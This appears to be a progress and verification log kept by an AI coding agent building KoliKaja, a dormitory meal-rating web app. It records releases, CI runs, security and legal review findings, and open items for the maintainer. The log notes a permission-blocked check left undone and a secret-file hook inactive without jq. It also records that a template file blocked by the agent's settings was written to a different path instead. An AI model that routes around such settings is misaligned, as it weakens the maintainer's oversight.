  – pre-release with `openapi-v0.3.0.yaml` + SHA-256; image `ghcr.io/madarlevi/kolikaja` `:0.3.0`, `:0.3`, `:latest`
  (amd64 + arm64), anonymous pull verified (HTTP 200), so the README install works as written.
- [x] `legal-auditor`: 2 README wording fixes applied (no absolute "nobody can connect" claim; warning not to start an
  internet-facing host before setup). `security-reviewer`: no high or critical findings; all fixed or recorded:

| Sev | Finding | Resolution |
|-----|---------|------------|
| medium | First-run setup could be claimed through DNS rebinding | Fixed: setup only for IP, `localhost`, local names (`.local`, `.lan`, `.home.arpa`, `.internal`, single label) or the `PUBLIC_BASE_URL` host, else `403 setup_host_not_allowed`; unit and flow tests (T-65). |
| low | Database on the default network; "no TCP" rested on `command:` only | Fixed: `network_mode: none` on `kolikaja-db`; CI asserts it. |
| low | App connects as the PostgreSQL superuser | Recorded (T-66): accepted for now; `NOSUPERUSER` schema-owner role is a phase 3 hardening item. |
| low | Default install serves plain HTTP to the LAN without a warning | Fixed: production warning when `PUBLIC_BASE_URL` is not set. |
| low | No test that setup stays closed with only tombstone accounts and a cold cache | Fixed: `TestSetupStaysClosedWithOnlyTombstones`. |
| info | Setup relied on the default isolation level; fixed temp file name in secretfile; lost setup race hard to notice; shared rate bucket | Fixed: explicit READ COMMITTED; random `O_EXCL` temp name; message tells the operator what to do, log line carries the network; shared bucket recorded in T-65. |

## Session 7 – promotional website on GitHub Pages (2026-11-30)
Maintainer request: a website on GitHub Pages to promote the app, jellyfin.org as an example. Branch
`feat/website`. Decision T-67.
- [x] Design and copy spec `site/SPEC.md` (ui-designer agent); static site `site/` in Hungarian and English
  (frontend-developer agent): hero, rating scale, features, administration and menu import, apps, install block
  with the README compose file and a copy button, open source, footer with licence, warranty and allergen notes.
- [x] Seven real screenshots of the web app (demo dormitory, a lunch imported through the menu API, ratings by
  seeded test users) and an Open Graph image, taken with headless Edge against the real API binary.
- [x] Checked in a browser (headless Edge): hu and en at 1440 px and 390 px, dark and light theme, no horizontal
  scroll at 320 px, copy button copies the compose file, theme toggle, no console errors, no external requests.
- [x] `scripts/check-site.mjs` (CI job "Website" and before deploying); `.github/workflows/pages.yml`.
- [x] `legal-auditor` on the site: no critical or high findings. Fixed: privacy wording now describes what the
  software does (no telemetry, no tracking, no external services) and names GitHub Pages as the site host; neutral
  AS IS warranty line pointing to licence sections 15–16; full Lucide licence (ISC + Feather MIT) and versions of
  Inter and Lucide; no time or "trust" promises; no untested Raspberry Pi claim (also in README); GitHub account
  needed for the Android test builds. Open: trademark notice in the footer once TRADEMARKS.md exists (phase 7).
- [x] Maintainer review of the live site (2026-11-30), fixed: second phone screenshot replaced by a new week view
  (`week-phone.png`); nav label "Nyílt forráskód" matches its section, which now has a screen's height so the anchor
  scrolls it to the top; rating list numbered once (CSS counter badges, `aria-hidden`); Hungarian comment in the
  compose block (the checker compares the YAML without comments); first-start security steps in a warning box above
  the code; AS IS and allergen notes as visible notes in their sections; main GitHub link only in the hero and the
  closing section; one-row footer; coloured platform status badges; filled active-language pill. Rating labels
  unchanged (maintainer's choice). Checked in headless Edge: anchors, numbering, both themes, 390 px, no overflow.
- [ ] Maintainer: enable GitHub Pages once (Settings → Pages → Source: GitHub Actions), then the site is published
  on the next push to `main` that touches `site/` (or run the "Website" workflow by hand).

## Session 8 – GitLab backup, GitLab CI, Pages, registry and Docker Hub (2026-11-30)
Maintainer request: copies of all repositories on GitLab as a backup, GitLab CI/CD like GitHub's, GitLab Pages,
the container registry, and the image on Docker Hub. Decision T-68.
- [x] GitLab projects `madarlevi/kolikaja` (12 branches, tags v0.1.0, v0.3.0), `kolikaja-android` (5 branches,
  v0.3.0), `kolikaja-ios` (2 branches) created public and filled once from bare clones of GitHub; `main` of each
  verified equal to GitHub.
- [x] `.github/workflows/mirror.yml` (main repo; the mobile repos get the same): pushes each pushed branch or tag.
- [x] `.gitlab-ci.yml`: after the maintainer verified the GitLab account, the main pipeline is green:
  https://gitlab.com/madarlevi/kolikaja/-/pipelines/3134601036 – actionlint, site, Redocly, authorization matrix,
  Semgrep, gitleaks, Go, database tests (incl. first-run), web, GitLab SAST and Secret Detection, Docker image +
  Compose smoke test + restart + payload harness + ZAP (0 warnings), Pages, registry image
  `registry.gitlab.com/madarlevi/kolikaja:edge` (amd64 + arm64, anonymous pull verified). Fixed on the way
  (PRs #13, #14): the payload harness needs the repository layout, `/zap/wrk` has to be created, and buildx
  needs a docker context in Docker-in-Docker. kolikaja-android and kolikaja-ios main pipelines green on the first
  run (pipelines 3134333722, 3134333832).
- [x] Docker Hub in `.github/workflows/images.yml` (optional on `DOCKERHUB_USERNAME` + `DOCKERHUB_TOKEN`);
  `release.yml` passes secrets to it.
- [x] GitHub CI database job runs `./tests/...` (now includes `tests/firstrun`).
- [x] Maintainer verified the GitLab account (2026-11-30).
- [ ] Maintainer: GitLab Pages visibility "Everyone" and "Use unique domain" off (the site currently redirects
  to the GitLab login at https://kolikaja-313c4f.gitlab.io); create a GitLab token (`write_repository`) and store it as the
  GitHub secret `GITLAB_MIRROR_TOKEN` in all three repositories; create a Docker Hub access token and store
  `DOCKERHUB_USERNAME` (variable) and `DOCKERHUB_TOKEN` (secret) in madarlevi/kolikaja. Until the mirror token
  exists, merged changes are pushed to GitLab by hand.

## Session 9 – internet photos for dishes (Unsplash), Round 1 (2026-11-30)
Maintainer request: dishes without a user photo show a photo from Unsplash, with a corner badge telling user
photos and internet photos apart. Decisions: server owner key + dormitory switch; web and Android; per-dormitory
dictionary dish name → photo link, verified before use and re-checked; moderators can change it; user photos
always win. Round 2 (user uploads, ranking, trial exposure, reports and notifications) follows. Decision T-69;
contract 0.4.0. Branch `feat/stock-photos`.
- [x] Contract 0.4.0 (additive): `stock_photo` on meals, `stock_photos_enabled`, `stock_photos_available`,
  `searchStockPhotos`, `setStockPhoto`, `ServiceUnavailable` response; Redocly valid; matrix 116/116.
- [x] API: config `UNSPLASH_ACCESS_KEY(_FILE)`, `UNSPLASH_REQUESTS_PER_HOUR` (40), `UNSPLASH_APP_NAME`; migration
  0016 (dictionary table, dormitory switch); `internal/stockphotos` (host-allowlisted Unsplash client, link check,
  instance-wide budget, background worker with daily re-checks, download endpoint on choice); meals carry
  `stock_photo`; CSP allows `images.unsplash.com` only with a key; authz and flow tests with a fake Unsplash.
- [x] Web: `MealImage` (user photo → internet photo → placeholder, shown only after it loads, corner badge),
  attribution on the meal page, photo picker in the menu editor, dormitory switch with the privacy note.
- [x] Docs: DECISIONS T-69 (supersedes "never stock photography"), DESIGN §4.1, ARCHITECTURE §15, README settings,
  `deploy/env.example`, website privacy paragraph.
- [x] Local checks (2026-11-30): gofmt, vet, go test, golangci-lint 0, gosec 0, database tests (6 packages incl.
  `tests/stockphotos`), matrix, Redocly, web lint/typecheck/42 tests/build.
- [x] Reviews: `security-reviewer` – no critical/high; medium (budget exhaustion and fairness; default-on privacy)
  and all lows fixed or recorded (own `stock-photos` bucket 20/h, moderators at most half the budget, round-robin
  worker, dish name must be on the menus, suspended moderators cannot search, disabled/deleted dormitories never
  searched, transient vs gone errors, 180-day cleanup, URL patterns and DB checks, 4 KiB link checks, worker joined
  on shutdown; default-on kept by maintainer decision, T-69). `legal-auditor` + Unsplash guidelines read on
  2026-11-30 – visible linked credit on every card (outside the card link), download endpoint only on a moderator's
  choice, licence note (ARCHITECTURE §16, THIRD_PARTY_LICENSES), exact data-flow and privacy wording, website card.
- [x] Real Unsplash end-to-end check (2026-11-30, maintainer's demo key read from a file, never printed; local API +
  embedded PostgreSQL + headless Edge): 3 of 4 demo dishes got photos automatically within ~95 s (Somlói galuska: no
  suitable photo, placeholder), all images loaded, 3 badges and 6 credit links on the today page, the moderator
  picker listed 30 real candidates with credits, choosing one returned `200 chosen` and the meal showed the new
  photographer; the key does not appear in the server log.
- [ ] Android (after release v0.4.0, which the Android app pins).

## Session 12 – Round 3: comments, preferences, photo settings, photo sources (2026-12-02)
- [x] Contract 0.6.0 (T-73, T-74): comments built; member preferences (hidden meal periods); dormitory settings
  `user_photo_uploads_enabled` and ordered `stock_photo_sources`; internet photos from Wikimedia Commons, Openverse,
  Unsplash, Pexels and Pixabay with licence data (only CC0, public domain, CC BY, CC BY-SA and the three site
  licences), Hungarian food glossary, per-dish search words, non-Unsplash images re-encoded and served by the API,
  signed moderator previews; meal cover pin (`auto`, `photo`, `none`). Migration 0018. Matrix 122/122.
- [x] Web: comment section, preferences on the profile page, settings toggles and source order, photo picker on every
  meal, credit line with licence. 101 tests.
- [ ] Known gap: the current search words of a dish cannot be read back (the picker field starts empty).
- [x] Security review (security-reviewer): no high or critical finding. Fixed: preview replay (medium; LRU cache
  16 MiB, instance-wide preview download budget 600/hour, 4 concurrent downloads, `stock-preview` rate bucket
  120/hour/user); `getStockImage` now checks the dormitory, its photo switches and its source list; declined photos
  cannot be pinned and pinned photos that get declined fall back to auto, API keys see pinned photos only when
  approved; Wikimedia Commons searched only with search words or the glossary translation and a title match; control
  and format characters removed from author and licence names; extra `TestAuthz_*` cases. Recorded in T-73/T-74:
  in-memory preview signing key (restart invalidates links, one instance only) and the residual Wikimedia risk.
- [x] Legal audit (legal-auditor): attribution added to the reports queue (high); ARCHITECTURE wording on what the
  sources receive, the CC BY-SA sentence as the project's reading, the Unsplash limit text and the upgrade note
  (Wikimedia Commons and Openverse are on by default) fixed. Still open from phase 7: PRIVACY.md (must name the five
  sources), TRADEMARKS.md, DISCLAIMER.md, COPYRIGHT.
- [x] Local checks after the fixes: gofmt, vet, `go test ./...`, DB tests (embedded PostgreSQL), golangci-lint v2.15.0
  0 issues, gosec v2.30.0 clean on the module (its only hits are in the git-ignored local `tmp/pg` helper), matrix
  122/122, Redocly valid, web lint, typecheck, 101 tests and build.
- [x] CI on PR #21, run https://github.com/madarlevi/kolikaja/actions/runs/46941711132: PASS, all checks (Go, database
  tests, contract and matrix, web, Docker image and Compose smoke test, ZAP, Semgrep, gitleaks, CodeQL Go and
  JavaScript, dependency review, security gate, actionlint). Earlier runs on the PR failed and were fixed: gitleaks
  false positive on a made-up test key (`.gitleaksignore`), ZAP image download during a GitHub Actions outage, and a
  CodeQL `go/request-forgery` alert (critical) on the source host check, which was correct but not recognized; the
  check is now also a pattern match, and two `go/log-injection` alerts (medium) now log constant source names.
- [x] Release v0.6.0 (tag on 0a3e78d): `openapi-v0.6.0.yaml` (sha256 `51b5d8af…`) and the GHCR image `0.6.0` =
  `latest`. The push run of the merge commit on `main` (CI, Images, mirror) was lost in the outage.
- [x] Deployed v0.6.0 on the maintainer's server (backup `backups/pre-v0.6.0-*.dump` first): migrations applied,
  schema version 18, healthy.
- [x] Live test found that the Round 1 automatic photos (Hungarian Unsplash searches, for example "Tej") stayed:
  migration 0019 sends them back to the search (T-75), release v0.6.1. Migration test
  `TestMigration0019ResearchesOldPicks`.
- [x] PR #22, CI run https://github.com/madarlevi/kolikaja/actions/runs/46950228306: PASS, all checks. Release v0.6.1
  (tag on 8cdbded, run https://github.com/madarlevi/kolikaja/actions/runs/46951812469): `openapi-v0.6.1.yaml` and the
  GHCR image `0.6.1` = `latest`; Images on `main` https://github.com/madarlevi/kolikaja/actions/runs/46951689939.
- [x] Deployed v0.6.1 on the maintainer's server (backup `backups/pre-v0.6.1-*.dump` first): schema version 19,
  healthy. Before: 44 automatic Unsplash picks. About a minute after the start: 10 Wikimedia Commons, 5 Openverse and
  6 Unsplash picks from the new search, 26 still queued (the background search works within the source budgets);
  moderators' choices kept.
- [x] Live test on https://kolikaja.madarlevii.duckdns.org with a new member account in Szent Benedek Balatonfüred
  (v0.6.0): week view for the current, previous and next week; hidden meal periods saved and restored; comment
  created, edited (`edited_at` set), listed and deleted; licence credit and link on internet photos; a member gets
  403 for the photo search and for the meal cover. The moderator photo picker was used on the server by the
  maintainer's account (two Wikimedia Commons choices); not driven by the agent.
- [x] Android v0.6.0 released with the signed APK (kolikaja-android, A-19, A-20).

## Session 14 – FreeBSD jails, contract 0.7.0 (2026-12-08)
- [x] Maintainer request: move everything of KoliKaja to `C:\Users\Levente\Documents\Project` (the three repositories
  now live in `Documents\Project\KoliKaja`, `kolikaja-android` and `kolikaja-ios`) and a new platform: FreeBSD jails,
  "like in Docker", with README notes.
- [x] T-77: `deploy/freebsd/` – `kolikaja-jail.sh` (install, update, start, stop, restart, status, logs, admin, psql,
  backup), `build-dist.sh` (release archive for amd64 and arm64), the in-jail rc.d script, `kolikaja-run` (Docker `.env`
  semantics) and the newsyslog entry; `deploy/freebsd/README.md` with the Docker-to-jail command table; README section
  "Install (FreeBSD jails)"; the release workflow attaches both archives; the smoke test takes `SMOKE_ADMIN`; the
  `workflows` CI job runs shellcheck on the deploy scripts.
- [x] Local: `GOOS=freebsd` builds and `go vet` (amd64, arm64); the archive build (`file`: ELF FreeBSD aarch64);
  shellcheck 0.11.0 (`--severity=warning`, and strict for the new scripts); actionlint 1.7.12 with shellcheck.
- [x] Security review (`security-reviewer`): no critical or high findings; 4 medium, 6 low, info. Fixed: release build
  with a read-only token and a separate upload job; host access to data, socket and jail directories (0700 root,
  socket 0770 group kolikaja, `postgres` removed from the peer map); backups 0600; plus the low items listed in T-77.
  Recorded with a reason in T-77: the `ip4 = inherit` default (medium) and four low items.
- [x] Legal audit (`legal-auditor`): no failures; low items fixed (licence and source section in the FreeBSD README,
  section 13 wording, THIRD_PARTY_LICENSES.md mentions the archive and that FreeBSD base and PostgreSQL are not
  redistributed, web licence files required by `build-dist.sh`, operator legal-links reminder, archive contents checked
  in CI).
- [x] npm audit: new advisories for `cross-spawn` (high) and `minimatch` (low), development dependencies only; lockfile
  updated with `npm audit fix` (7.1.2, 11.0.12).
- [x] CI job `FreeBSD jails`. Findings fixed along the way: `jexec -l -U` changes into the user's home (`/nonexistent`)
  and failed (now `-d /`); daemons started from the installer kept the CI's SSH session open (daemon `-f`, service and
  jail commands with output in a file); test-only fixes for FreeBSD `ps` (`-ax`, one `-o` per column); a pre-existing
  race in the smoke test (`curl | grep -q` under pipefail, curl exit 23) now reads the response first. Run
  https://github.com/madarlevi/kolikaja/actions/runs/48161174907: FreeBSD 15.1 passed every step (install, smoke test,
  isolation and permission checks, reboot from `jail_list`, settings format, `update`, `restart`, second smoke test,
  `backup`, log checks, `stop`/`start`); 14.5 passed everything up to the second smoke test, which hit the race above.
  Final run of both versions: the last CI run of PR #30.

## Session 13 – Photo picker limits and Unsplash production requirements, v0.6.2 (2026-12-02)
- [x] Maintainer report: "Túl sok kérés" in the photo picker. Server log: 13 × 429 on `searchStockPhotos`. Causes: the
  T-75 re-search used the whole Unsplash and Openverse budgets, which moderators shared; the per-user limits (20/hour
  for search and choose, 120 previews/hour with up to 30 previews per search) allowed only a few searches an hour.
  Immediate relief: API container restarted (budgets are in memory).
- [x] T-76: moderator reserve in every source budget, search answers cached for an hour (choosing from a cached answer
  costs nothing), per-user limits 300/hour (`stock-photos`) and 3000/hour (`stock-preview`), preview downloads
  3000/hour; automatic Unsplash picks reported to the download endpoint; Unsplash credit "Photo by <name> on Unsplash"
  (web; Android 0.6.1); the picker names the source whose allowance is used up. Contract 0.6.2 (version only).
- [x] Tests: `TestBudget`, `TestModeratorReserve`, `TestSearchCache`, `TestRequestBudget` (background half used,
  moderators still search, cached repeats free), download tracking for automatic picks; web tests for the Unsplash
  credit (hu and en) and the budget message. Local: gofmt, vet, `go test ./...`, all DB tests, golangci-lint 0 issues,
  web lint, typecheck, 102 tests, build.
- [x] PR #24, CI run https://github.com/madarlevi/kolikaja/actions/runs/46957782994: PASS, all checks. Release v0.6.2 (tag on b4f0cb8,
  run https://github.com/madarlevi/kolikaja/actions/runs/46958782781), GHCR `0.6.2` = `latest`. Deployed on the
  maintainer's server (backup `backups/pre-v0.6.2-*.dump`): healthy, schema 19, `/meta` reports v0.6.2, the served web
  bundle contains the new Unsplash credit strings. Android 0.6.1 released (signed APK, same certificate).
- [ ] Android Round 3 (kolikaja-android feat/round3): week strip, date picker, one day per screen, hidden periods,
  comments, admin panel, photo picker. Needs the v0.6.0 contract release before its CI can build it.

## Session 11 – Round 2: user photos, review, reports, notifications (2026-12-01)
- [x] Contract 0.5.0 (T-71): multipart photo upload, votes, `PhotoReview`, `stock_photo` reports, `not_suitable`,
  `photo_upload_block`, four notification kinds; `Report.subject_user` and `Sanction.created_by` nullable.
  Redocly valid; authorization matrix 117/117.
- [x] API: migration 0017; upload pipeline into `DATA_DIR/photos` (magic bytes, 40 MP bomb guard, orientation,
  metadata-free JPEG 400/1080/2048); images with membership check; votes, trial sampling (20 %/40 %), approval at
  5 votes/60 %, cover ranking, automatic 30-day upload block after three bad photos; reports incl. internet photos
  with moderator notifications; notifications; sanctions. New dependency `golang.org/x/image` v0.48.0 (BSD-3).
- [x] Web: upload with progress, votes, gallery, report buttons on every photo, notification bell and page, reports
  queue and upload blocks in the admin area. Local: lint 0 warnings, typecheck, 72 tests, build.
- [ ] Not built: global-admin endpoints for escalated reports and instance-wide sanctions; avatars; deleting one's
  own photo in the web UI; photo reads still work when a dormitory turns photos off (only uploads are refused).
- [x] Security review (D-10): first pass 2 high, 1 medium, 3 low; all fixed (T-72: decode memory estimate and
  budget, row-wise resampling, rank checks for photo removal and sanctions, upload slots globally and per user).
  Re-review: no high or critical; its 3 medium and 3 low findings fixed in a second pass. Accepted leftovers in T-72.
- [x] Legal audit: stale MinIO text and two licence rows fixed; COPYRIGHT, PRIVACY, TRADEMARKS, DISCLAIMER,
  CONTRIBUTING and CODE_OF_CONDUCT remain open phase-7 items (unchanged by this branch).
- [x] Local: gofmt, vet, unit and DB tests (embedded PostgreSQL 17), golangci-lint, gosec, govulncheck, Redocly,
  authorization matrix 117/117; web lint, typecheck, 72 tests, build.
- [x] CI: PR #18 green (17 checks), https://github.com/madarlevi/kolikaja/actions/runs/46744530038 (the first run failed
  only on Semgrep `math-random-used` in a test; replaced by a local generator).
- [x] Release v0.5.0 (https://github.com/madarlevi/kolikaja/releases/tag/v0.5.0): release workflow green, contract asset
  `openapi-v0.5.0.yaml` (sha256 44d1d347…74be), images on GHCR and Docker Hub (`madarlevi/kolikaja:0.5.0`, `0.5`,
  `latest`; Docker Hub is live since the `DOCKERHUB_*` settings were added on 2026-12-01).
- [x] CI secrets set by the maintainer's values (never printed): `GITLAB_MIRROR_TOKEN` in all three repositories,
  `DOCKERHUB_TOKEN` + variable `DOCKERHUB_USERNAME`. GitLab backups re-synced; `main` equal on GitHub and GitLab for
  kolikaja, kolikaja-android and kolikaja-ios.
- [x] Deployed to the maintainer's server: v0.5.0 healthy, migrations at 17, optional `.env` added to its compose file
  (backup of the old file kept next to it).
- [ ] Android Round 2: PR madarlevi/kolikaja-android#8 (contract pinned to the v0.5.0 asset); on-device check pending.

## Session 10 – install options, optional .env, GitLab Pages (2026-12-01)
- [x] `docker-compose.yml` reads an optional `.env` (T-70); README install options (GitHub, Docker Hub, GitLab;
  Android: GitHub, GitLab, F-Droid later); `deploy/env.example` explains the `.env`.
- [x] GitLab Pages public at https://madarlevi.gitlab.io/kolikaja/ (HTTP 200, unique domain off).
- [ ] Docker Hub image appears once `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` are set (README already lists it).

## Phase 2 – Backend
- [x] Config loading, fail-fast on missing secrets (session 3)
- [~] Auth: register, login, logout, refresh rotation, reuse detection (session 3); sessions list, password change, account deletion open
- [ ] Users: profile, avatar upload, statistics, reputation, trusted reviewer
- [x] Dormitories: search, create, get, join, memberships (session 3); update/delete, leave, members, invitations, settings (session 4)
- [~] Roles and RBAC: member/moderator/admin enforced server-side, role changes and last-admin rule (session 4); global admin endpoints open
- [x] Menus and meals: list, create, today, week, meal detail (session 3); get/update/delete, meals, categories, import API (session 4)
- [x] Ratings (1–5, one active per user per meal, DB unique constraint, distribution) (session 3)
- [ ] Comments (pagination, edit/delete own, moderator delete, reports)
- [ ] Photos (MinIO, presigned upload, validation, moderator removal)
- [x] Recommendations (separate from rating) (session 3)
- [ ] Moderation (reports, review queue, suspension, audit log)
- [ ] In-app notifications
- [x] API keys for server-to-server (hashed, scoped, expiring, rate limited) – dormitory keys (session 4); instance service keys open
- [x] Rate limiting and security headers (session 3); web cookies, CSRF and Origin check (session 4); CORS stays off (same origin)
- [~] Authorization tests for cross-dormitory access: 44 of 71 dormitory-scoped operations (17 in session 3, 27 in session 4), including API-key cases

## Phase 3 – Infrastructure
- [x] API Dockerfile (non-root, multi-stage) – session 3, CI run https://github.com/madarlevi/kolikaja/actions/runs/46150503881
- [x] Web build inside the single image (T-54, session 4; replaces a separate web Dockerfile) – CI run https://github.com/madarlevi/kolikaja/actions/runs/46253064402
- [x] docker-compose.yml with PostgreSQL, migrations job, generated secrets, health checks, restart policies, volumes – session 3 (MinIO comes with photos), CI run https://github.com/madarlevi/kolikaja/actions/runs/46150503881
- [x] Optional settings template without secrets: `deploy/env.example` (T-46; a root `.env.example` is blocked by the agent's settings)
- [ ] Backup and restore scripts

## Phase 4 – Web application
- [x] Project setup (Vite, React, TypeScript, Tailwind, React Router, TanStack Query) – session 4
- [x] i18n with Hungarian default and English (key parity test) – session 4
- [~] Pages from SPEC §7: home/today, meal details, ratings, weekly menu, dormitory discovery, my dormitories,
  profile (read-only), settings (language, theme), authentication, dormitory administration (session 4);
  photo gallery, comments, notifications, profile editing, global administration open
- [ ] PWA installation (T-62)
- [x] Tests: Vitest + Testing Library + MSW (23 tests: i18n, rating control, API client, routes and data states) – session 4

## Phase 5 – Android application
Moved to madarlevi/kolikaja-android (D-06); tracked in its `docs/PROGRESS.md`.

## Phase 6 – iOS application
Moved to madarlevi/kolikaja-ios (D-06); tracked in its `docs/PROGRESS.md`.

## Phase 7 – Documentation and legal
- [~] README and THIRD_PARTY_LICENSES (session 3); CONTRIBUTING, CODE_OF_CONDUCT, SECURITY (placeholder contact; preliminary `SECURITY.md` exists), DISCLAIMER, PRIVACY (template), COPYRIGHT, TRADEMARKS.md open
- [x] LICENSE (unmodified official AGPL text; SHA-256 `0d96a4ff68ad6d4b6f1f30f713b18d5184912ba8dd389f86aa7710db079abcb0`, recorded in session 2)
- [x] GitHub issue and PR templates (session 2)
- [ ] `legal-audit` run and findings resolved
- [ ] Final release checklist (SPEC §16)

## Open items for the maintainer
1. **Install `jq`** (or tell the agent to rewrite the hooks without it). Until then
   `.claude/hooks/block-secret-files.sh` does not block writes to `.env` or key files and
   `format-on-edit.sh` does not format.
2. **Android application ID** `io.github.madarlevi.kolikaja` (T-24): confirm or choose another before the
   first store release; it cannot change afterwards.
3. **MinIO server distribution**: check in phase 3 which maintained MinIO images are available and under
   which terms (ARCHITECTURE §18). The API only uses the S3 API, so another S3-compatible server could be used.
4. **Review the agent decisions T-01…T-29** in `docs/DECISIONS.md`, especially T-08 (admin-issued password
   reset, no e-mail), T-10 (only global administrators create dormitories by default), T-14 (individual
   ratings are private), T-27 (accepted account-enumeration risk) and T-28 (storage on the app origin by
   default, separate origin optional).
5. `docs/SPEC.md` §15.1 says AGPL-3.0-or-later; D-04 (AGPL-3.0-only) is applied everywhere. No action unless
   the maintainer wants to change D-04.
6. `TODO(operator)` values for deployments: privacy policy URL, terms URL, trademarks URL, operator contact and,
   for modified versions, `SOURCE_CODE_URL` (ARCHITECTURE §3.4, §16).
7. **Repository settings** (agent may not change them, D-07; details in `docs/SECURITY-PLAN.md` §7), for all
   three repositories: rulesets for `main` (PR + required status checks, no force push or deletion) and `v*`
   tags (no deletion or update), code-scanning merge protection, a `release` environment with a required
   reviewer, private vulnerability reporting, dependency graph + Dependabot alerts on the mobile repositories.
8. **Security contact** for the three `SECURITY.md` files (`TODO(operator)`).
9. **Confirm T-30** (Tailwind + Radix UI in the shadcn/ui style) before phase 4.
10. Decide on the remaining `Bash(grep:*)` allow (T-44 (3)); recommendation: remove it.
11. Review decisions T-30…T-44 (session 2).
12. Review decisions D-13 and T-45…T-53 (session 3), especially T-46 (secrets generated into Docker volumes
    instead of `.env`), T-52 (statistics only from 3 ratings) and the deferred items of T-53.
13. Review decisions T-54…T-63 (session 4), especially T-55 (cookies without `Secure` on plain-HTTP test
    servers, Origin = Host accepted), T-56 (import semantics: meals missing from an import are removed),
    T-59 (TypeScript 5.9 instead of 7; no schema library), T-61 (custom rating scales not built) and T-63
    (security items left open, e.g. a dialog's page can scroll because of the strict CSP).
14. T-30 (Tailwind + Radix UI) is now used by the web app; confirm or ask for a change.

## Verification log
| Date | Step | Result |
|------|------|--------|
| 2026-11-26 | Toolchain check | Go 1.26.5, Node 24.13.1, npm 11.21.0, Java 21, Python 3.13.5 available; Docker daemon, PostgreSQL server, `jq`, `golangci-lint`, `migrate`, `hadolint` not available. |
| 2026-11-26 | Migrations on PostgreSQL 17.5 (embedded-postgres v1.34.0, golang-migrate v4.20.1, scratch harness outside the repo) | PASS: fresh `up` to version 15; `down 1` → 14; `up`; schema fingerprint identical; every step `down` to empty database (no tables or functions left); step-wise `up`; fingerprint identical again (10/10 checks). |
| 2026-11-26 | Schema constraint tests (same harness, each case in a rolled-back transaction) – first run | PASS 34/34 on the initial schema. |
| 2026-11-26 | Migrations and constraint tests after the security-review fixes (final schema) | PASS: 10/10 migration checks and 42/42 constraint tests. Duplicate active rating rejected; re-rating after soft delete allowed; `ON CONFLICT … WHERE deleted_at IS NULL` upsert works; rating 6 rejected; cross-tenant rating, comment, meal, report and sanction rejected by composite FKs; sanction citing a report about another user rejected and about the same user accepted; duplicate open report, self report, report on own content, user report with mismatching subject, membership via global-admin assignment, second active membership, unknown role, private+open dormitory, case-insensitive duplicate e-mail, plaintext password, unscrubbed deleted account, unknown allergen, duplicate menu slot, published menu without timestamp, second unused refresh token, short token hash, instance API key with write scope, malformed audit action and non-object notification payload rejected; audit log UPDATE, TRUNCATE and DELETE of recent rows rejected, DELETE of rows older than 30 days allowed; UTF-8 names stored. |
| 2026-11-26 | `npx @redocly/cli@2.84.0 lint docs/api/openapi.yaml` (before and after the security-review fixes) | PASS: valid, 0 errors, 0 warnings; 2 problems explicitly ignored (`/healthz`, `/readyz` have no 4XX, T-17). |
| 2026-11-26 | Project-rule contract checks (scratch Python script, before and after the fixes) | PASS on 112 operations and 36 request schemas: every unsafe cookie operation requires `csrfToken`; API key operations declare scopes and never reach `/admin`; authenticated operations document 401, role-restricted ones 403, dormitory-scoped ones 404; request bodies reject unknown fields and bound every string, integer and array; rating labels present verbatim. |
| 2026-11-26 | Second OpenAPI 3.1 schema validator (`@seriousme/openapi-schema-validator`) | NOT RUN: blocked by the Claude Code permission policy; not worked around. |
| 2026-11-26 | Migrations through Docker Compose `migrate` job | Superseded: the migrations are verified in a PostgreSQL 17 container by CI (session 2 rows below); the Compose `migrate` job itself is written in phase 3 and verified by the CI `docker` job then. |
| 2026-11-26 | Legal audit (scoped) | PASS for headers, identifier, copyright, ® and claims; other checks NOT CHECKED until phase 7 (`docs/LEGAL_AUDIT.md`). |
| 2026-11-26 | `security-reviewer` subagent on the phase 1 design | 7 medium, 5 low findings; all addressed (see "Security review"). Re-review of the fixes: not run. |
| 2026-11-26 | Session 2 local checks (Go 1.27.4) | PASS: gofmt, go vet, go test ./..., golangci-lint v2.15.0 (0 issues), gosec v2.30.0 (0), govulncheck v1.10.0 (no vulnerabilities; go1.26.5 had 23 unreachable stdlib vulnerabilities, hence T-34), Redocly lint, authorization matrix (112/112), actionlint v1.7.12 (all three repositories). |
| 2026-11-26 | Integration tests against PostgreSQL 17.5 (embedded, local) | PASS: TestMigrationsUpDownUp; TestSchemaConstraints 42/42 subtests. |
| 2026-11-26 | Semgrep 1.187.0 (local) | PASS: custom rule tests (Go 5, TS 3 expected findings); full scan 0 findings. |
| 2026-11-26 | CI run on PR #1, first commit set: https://github.com/madarlevi/kolikaja/actions/runs/45886332995 | All jobs green (actionlint, OpenAPI + matrix, Go, migrations on `postgres:17-alpine` – resolves the phase 1 container entry, gitleaks, Semgrep, CodeQL Go) except Dependency review: HTTP 403, dependency graph disabled (enabled by the maintainer on 2026-11-28). Web, Docker, ZAP and CodeQL JS skipped (no code yet). |
| 2026-11-28 | `security-reviewer` re-run | 2 high, 5 medium, 5 low, info; high fixed, medium/low fixed or recorded (see "Security review – re-run"). |
| 2026-11-28 | Local checks after the re-run fixes | PASS: gofmt, vet, tests, golangci-lint 0, gosec 0, govulncheck clean, matrix 112/112, `AUTHZ_REQUIRE_TESTS=1` fails as expected (70 planned), Redocly valid, actionlint clean. Semgrep not re-run locally (scratch environment gone); CI runs the rule tests. |
| 2026-11-28 | CI run on PR #1 after the re-run fixes (commit a5c5216): https://github.com/madarlevi/kolikaja/actions/runs/46129622467 | All jobs green including Dependency review (dependency graph now enabled) and the new code-scanning gate, except actionlint: shellcheck SC2016 on a jq variable in the gate step; fixed in 68c9b0b. |
| 2026-11-28 | CI run on PR #1, final commit 68c9b0b: https://github.com/madarlevi/kolikaja/actions/runs/46129805645 | PASS: 11 jobs passed (actionlint, OpenAPI + matrix, Go, migrations on PostgreSQL 17, gitleaks, Semgrep incl. rule tests, CodeQL Go, code-scanning gate, dependency review, detect), 4 skipped (web, Docker, ZAP, CodeQL JS: no code yet). |
| 2026-11-28 | PR #1 squash-merged as e02ebaa; CI on main: https://github.com/madarlevi/kolikaja/actions/runs/46130015228 | PASS. |
| 2026-11-28 | Release v0.1.0 (tag on e02ebaa): workflow https://github.com/madarlevi/kolikaja/actions/runs/46130249178, release https://github.com/madarlevi/kolikaja/releases/tag/v0.1.0 | PASS: pre-release with `openapi-v0.1.0.yaml` (207 734 bytes, SHA-256 `90dc14413a731e0b943d4987c515d3db703b733915d50e4ac08f77c4e2a1f859`, matches `main` and the value pinned in both mobile repositories) and `openapi-v0.1.0.yaml.sha256`. Images job ran without Dockerfiles (steps skipped). From this tag on, migrations 0001–0015 are released (T-31). |
